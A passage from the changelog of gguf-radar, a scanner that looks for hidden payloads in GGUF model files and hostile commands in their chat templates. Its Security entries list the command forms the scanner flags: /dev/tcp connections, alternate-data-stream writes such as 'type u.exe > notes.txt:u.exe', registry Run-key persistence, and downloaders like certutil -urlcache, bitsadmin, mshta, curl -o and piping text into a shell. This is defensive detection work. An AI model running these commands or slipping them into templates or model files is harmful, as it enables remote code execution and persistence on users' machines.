- The zero-scale check and `sanitize` cover the nine `IQ` formats: `IQ1_S`, `IQ1_M`, `IQ2_XXS`, `IQ2_XS`, `IQ2_S`, `IQ3_XXS`, `IQ3_S`, `IQ4_NL` and `IQ4_XS`. A block in the pattern that llama.cpp's quantizers write for weights that are all zero counts as empty. Because real indexes are nearly flat, the flatness test is replaced by two tests: a stretch of two or more zero-scale blocks with data must lie next to a tiny scale or fill whole rows, and a flat window must not look more like random bytes than like the ordinary blocks of its tensor. Both tests use counts over the ordinary blocks of the tensor, and the second test leaves out blocks whose scale is at most 8 steps, so an `IQ` tensor that holds zero-scale blocks with data is read twice. An `IQ4_NL` or `IQ4_XS` tensor with fewer than 1024 ordinary blocks, such as a tensor in which every scale is zero, gets the plain flatness test instead of the second test. In the other `IQ` formats, only the first test runs on such a tensor, and its zero-scale blocks with data are reported as not compared in `zero_scale_uncompared_blocks` and in a note, without a change to the verdict. A scale is tiny when it is zero, at most 1/16 of the median scale of the ordinary blocks of the tensor or at most 8 times the smallest step of a 16-bit float. The last limit keeps a tensor of nearly all tiny weights from being flagged, because its few scales that do not round to zero are only one or two steps. For the same reason, blocks with such a tiny scale are not used as ordinary blocks in the second test, so a tensor whose ordinary blocks nearly all have tiny scales is treated like a tensor with fewer than 1024 ordinary blocks. The memory that these tests use does not grow with the size of a tensor, and a tensor of a few blocks does not cost them as much time as a large one. `sanitize` clears only the zero-scale blocks that hold data, so a block that holds only the pattern for zero weights stays as it is. File signatures and readable text are looked for as in the other formats. Tested on blocks written by llama.cpp's own quantizers and on seven small public `IQ` files that are added to `scripts/clean_models_files.txt`. None of them gave a finding. The first version of these tests was also run on 31 large `IQ` files without a finding, but that run was not repeated after the tests were changed. [How the checks work](docs/how-it-works.md#the-iq-formats) describes the tests. Thanks to @myamada9999 for the `IQ` formats in #14.

### Security

- The template check recognises three more kinds of commands. A Bash redirection to or from `/dev/tcp/HOST/PORT` or `/dev/udp/HOST/PORT` opens a network connection and gives `MALICIOUS` as `remote_payload_download`, also when the host or the port is a shell variable. The path without a redirection gives `SUSPICIOUS` as `bash_network_path`. A write to an NTFS alternate data stream, such as `type u.exe > notes.txt:u.exe`, `certutil -decode a.b64 notes.txt:p` or `Set-Content -Stream`, gives `MALICIOUS` as `alternate_data_stream_write`. `Unblock-File` and the `Zone.Identifier` stream give `SUSPICIOUS` as `zone_identifier_reference`. A registry change gives `MALICIOUS` as `registry_persistence` when `reg add`, `reg copy`, `reg restore`, `reg load` or a PowerShell command such as `Set-ItemProperty` or `New-Item` touches a key that starts programs or holds policies, such as `CurrentVersion\Run`, `RunOnce`, `Winlogon`, `Image File Execution Options` or `Policies`. Other registry changes with `reg`, `regedit /s` or a PowerShell command on `HKLM:`, `HKCU:` or `Registry::` give `SUSPICIOUS` as `registry_change`. None of these patterns occurs in 101 chat templates of public models or in 48 harmless texts with CSS, code examples, quoted Markdown, web addresses with ports, Windows paths and times. [Limitations](docs/limitations.md) lists the forms that are not recognised. Thanks to @zachisfine for suggesting these three kinds of commands.
- The template check also reads the pieces of text in a template with a line break between them. Before, the pieces were joined directly, so a command at the start of a piece was missed when the piece before it ended with a letter, as in `{'role': 'system', 'content': 'curl -o ...'}`. A match that runs across such a line break is left out when the template always prints the two pieces directly one after the other, because then the direct join already shows the true text. Any other match across a line break is a command split over several strings. It is reported one level lower, so a critical pattern gives `SUSPICIOUS` and not `MALICIOUS`, because the check does not run the template and cannot know how the strings are combined.

### Changed

- Development happens on the `dev` branch, and `main` holds released versions only. A `Release` workflow builds each tagged version, attests the packages and attaches them to the GitHub release with their SHA-256 hashes, and uploads them to PyPI with trusted publishing. The actions in the workflows are pinned to commit hashes.
- A file whose `IQ` tensors point past the end of the file is now reported as `ERROR`, as files with the other inspected formats already were, because the zero-scale check reads these tensors.
- The installation instructions use the package on PyPI, and the links in the README work on the PyPI project page.
- The source distribution contains `tests/reference_dequant.py` and the `scripts/` directory, so its tests can run.

## [0.1.3] - 2026-11-29

### Added

- The `compare-template` command compares the chat template of a GGUF file or of a Hugging Face repository with the template of the original model, without depending on attack patterns. The original model must be named with `--base`, because the metadata of a file cannot vouch for itself. It reports `IDENTICAL`, `OLDER` or `DIFFERENT`, prints a diff and the findings of the template check for both sides, and exits with 0, 2 or 1. `OLDER` means that the template equals an earlier revision of the base. The command reads every GGUF file of a repository, repeats failed requests and writes control characters of the model file in a visible form. [Comparing a chat template with the original model](docs/comparing-templates.md) describes it.
- A check against clean public models. `scripts/check_clean_models.py` scans 19 pinned Hugging Face repositories without a download and 7 pinned GGUF files that it downloads completely, and it fails if any of them is not `CLEAN`. The `Clean models` workflow runs it every week and in pull requests that change `src/`. [Contributing](CONTRIBUTING.md#check-against-clean-public-models) describes how to run it.

### Security

- The template check recognises templates that download their payload from another host. Commands such as `iwr`, `irm`, `certutil -urlcache`, `bitsadmin /transfer`, `mshta`, `curl -o` and `wget -O`, and text that is piped into a shell or a script interpreter, now give `MALICIOUS`. Before, several of these forms gave only `SUSPICIOUS` because of the web address, and a command without `http://` could pass as `CLEAN`.
- `scan` checks every GGUF file in a Hugging Face repository. Before, it skipped files named like the second or third part of a split model, so a file could be hidden from the scan by its name.
- Text from model files and repositories is written with control characters in a visible form in the output of `scan`, `sanitize` and `compare-template`. A file name, a template or a metadata value could contain escape sequences that changed what the terminal showed. The JSON reports escape all non-ASCII characters.

### Changed

- `--max-files` of `scan` has no limit by default. When a limit leaves files out, the output and the JSON report list them, and the repository is reported as `ERROR` and not as `CLEAN`.

### Fixed

- A chat template that uses the `generation`, `break` or `continue` tag is no longer reported as `SUSPICIOUS` for a syntax error. These tags belong to the Jinja2 setup of the Transformers library, and real templates use them. The model `ggml-org/SmolLM3-3B-GGUF` was affected. Everything inside a `generation` tag is still inspected.

## [0.1.2] - 2026-11-28

### Added

- Zero-scale blocks are now checked and cleaned in `Q4_0`, `Q5_0`, `Q2_K`, `Q3_K`, `Q5_K` and `Q6_K` tensors, as well as in `Q8_0` and `Q4_K` tensors. File signatures and readable text are looked for in all of them. The flatness test is used for `Q2_K`, `Q3_K`, `Q4_0` and `Q6_K`, where real quantizer output was measured to be clearly apart from random bytes. It is not used for `Q5_K` and `Q5_0`, where it was not.
- In `Q2_K`, `Q4_K` and `Q5_K`, a block with a zero `d` and a non-zero `dmin` is now counted, checked and cleaned. Its values are unused, and in a test model with very small weights most of the affected `Q4_K` blocks were of this kind.

### Changed

- All tensors are scanned for zero-scale bytes. Before, the scan stopped after 128 tensors, so data in a later tensor was not seen. `scan_local_gguf` and `scan_dead_blocks` still accept a limit.
- Tensors are read in pieces of 64 MiB, in the scan and in `sanitize`, so a tensor of several gigabytes no longer has to fit into memory. A program header or readable text that crosses the border between two pieces is still found, and the report does not depend on the size of the pieces.
- A scale stored as negative zero is a finding only in `Q8_0` and `Q4_K`. The quantizers of `Q4_0`, `Q5_0`, `Q3_K` and `Q6_K` write negative zero themselves, so it counts there as an ordinary zero scale.
- A scan of a local file now reads the whole file, so it takes about as long as reading the file once. Before, most of the weights were skipped.
- Readable text in zero-scale bytes is reported only when it fills at least 128 bytes in consecutive blocks, uses at least 16 different characters and contains spaces or line breaks in the way that text does. [How the checks work](docs/how-it-works.md#zero-scale-blocks) lists the conditions. Text with few or no spaces, such as Base64 data, is no longer reported as text, except in a `Q8_0` block that the quantizer cannot have written.
- A tensor with more `MZ` markers than the scan can follow is reported as holding an excessive number of Windows program markers.
- `sanitize` no longer scans the zero-scale blocks of the input a second time. It reads each tensor once.

### Fixed

- A clean `Q4_K` model is no longer reported as `MALICIOUS` because its leftover bytes look like text. This happened in 0.1.1 with a real quantizer run on a tensor that held a tight group of very small positive weights and a few larger ones.
- A Windows program hidden in zero-scale bytes is now found even when many `MZ` byte pairs that are not programs come before it.

## [0.1.1] - 2026-11-28

### Fixed

- Clean models are no longer reported as `MALICIOUS` because of bytes under zero scales. The quantizer leaves such bytes behind when a very small scale rounds to zero, which happens in models with pruned, untrained or very small weights. These blocks are now counted and shown as a note, and they do not change the verdict. Thanks to @zachisfine for the report and the analysis in #1.

### Changed

- Zero-scale bytes now give `MALICIOUS` only when they contain a known file signature or readable text. They give `SUSPICIOUS` when a `Q8_0` block cannot have been written by the quantizer or when a stretch of 4096 bytes is as flat as encrypted data.
- The JSON report has the new fields `zero_scale_data_blocks`, `zero_scale_content` and `zero_scale_tensors`. The field `dead_block_payloads` now counts only the blocks whose bytes do not look like quantizer output.
- The template rule in `rules/gguf_supply_chain_threats.yar` no longer contains two indicators from test repositories.
- The rebuild code now checks that the lists it pairs up have the same length.

### Added

- Continuous integration with linting, tests on Python 3.10 to 3.13, a YARA compile check and a package build.
- A user guide in `docs/`, a security policy, a contributing guide, a code of conduct, issue and pull request templates and a citation file.
- The `sanitize` summary now says that the model weights are unchanged instead of printing a measured value that was never computed.

## [0.1.0] - 2026-11-27

### Added

- `scan` for local GGUF files, folders, Hugging Face repositories, file links and target lists, with JSON output.
- Static chat template audit for GGUF files and for `tokenizer_config.json`, `chat_template.json` and `chat_template.jinja`.
- Detection of bytes after the last tensor, non-zero alignment padding, zero-scale block data and negative-zero scales.
- `sanitize` for a canonical rebuild of GGUF files with identical dequantized weights.
- YARA rules.

[Unreleased]: https://github.com/Root0ne/gguf-radar/compare/v0.2.8...HEAD
[0.2.8]: https://github.com/Root0ne/gguf-radar/compare/v0.2.7...v0.2.8
[0.2.7]: https://github.com/Root0ne/gguf-radar/compare/v0.2.6...v0.2.7
[0.2.6]: https://github.com/Root0ne/gguf-radar/compare/v0.2.5...v0.2.6
[0.2.5]: https://github.com/Root0ne/gguf-radar/compare/v0.2.4...v0.2.5
[0.2.4]: https://github.com/Root0ne/gguf-radar/compare/v0.2.3...v0.2.4
[0.2.3]: https://github.com/Root0ne/gguf-radar/compare/v0.2.2...v0.2.3
[0.2.2]: https://github.com/Root0ne/gguf-radar/compare/v0.2.1...v0.2.2
[0.2.1]: https://github.com/Root0ne/gguf-radar/compare/v0.2.0...v0.2.1
[0.2.0]: https://github.com/Root0ne/gguf-radar/compare/v0.1.9...v0.2.0
[0.1.9]: https://github.com/Root0ne/gguf-radar/compare/v0.1.8...v0.1.9
[0.1.8]: https://github.com/Root0ne/gguf-radar/compare/v0.1.7...v0.1.8
[0.1.7]: https://github.com/Root0ne/gguf-radar/compare/v0.1.6...v0.1.7
[0.1.6]: https://github.com/Root0ne/gguf-radar/compare/v0.1.5...v0.1.6
[0.1.5]: https://github.com/Root0ne/gguf-radar/compare/v0.1.4...v0.1.5
[0.1.4]: https://github.com/Root0ne/gguf-radar/compare/v0.1.3...v0.1.4
[0.1.3]: https://github.com/Root0ne/gguf-radar/compare/v0.1.2...v0.1.3
[0.1.2]: https://github.com/Root0ne/gguf-radar/compare/v0.1.1...v0.1.2
[0.1.1]: https://github.com/Root0ne/gguf-radar/compare/v0.1.0...v0.1.1
[0.1.0]: https://github.com/Root0ne/gguf-radar/releases/tag/v0.1.0
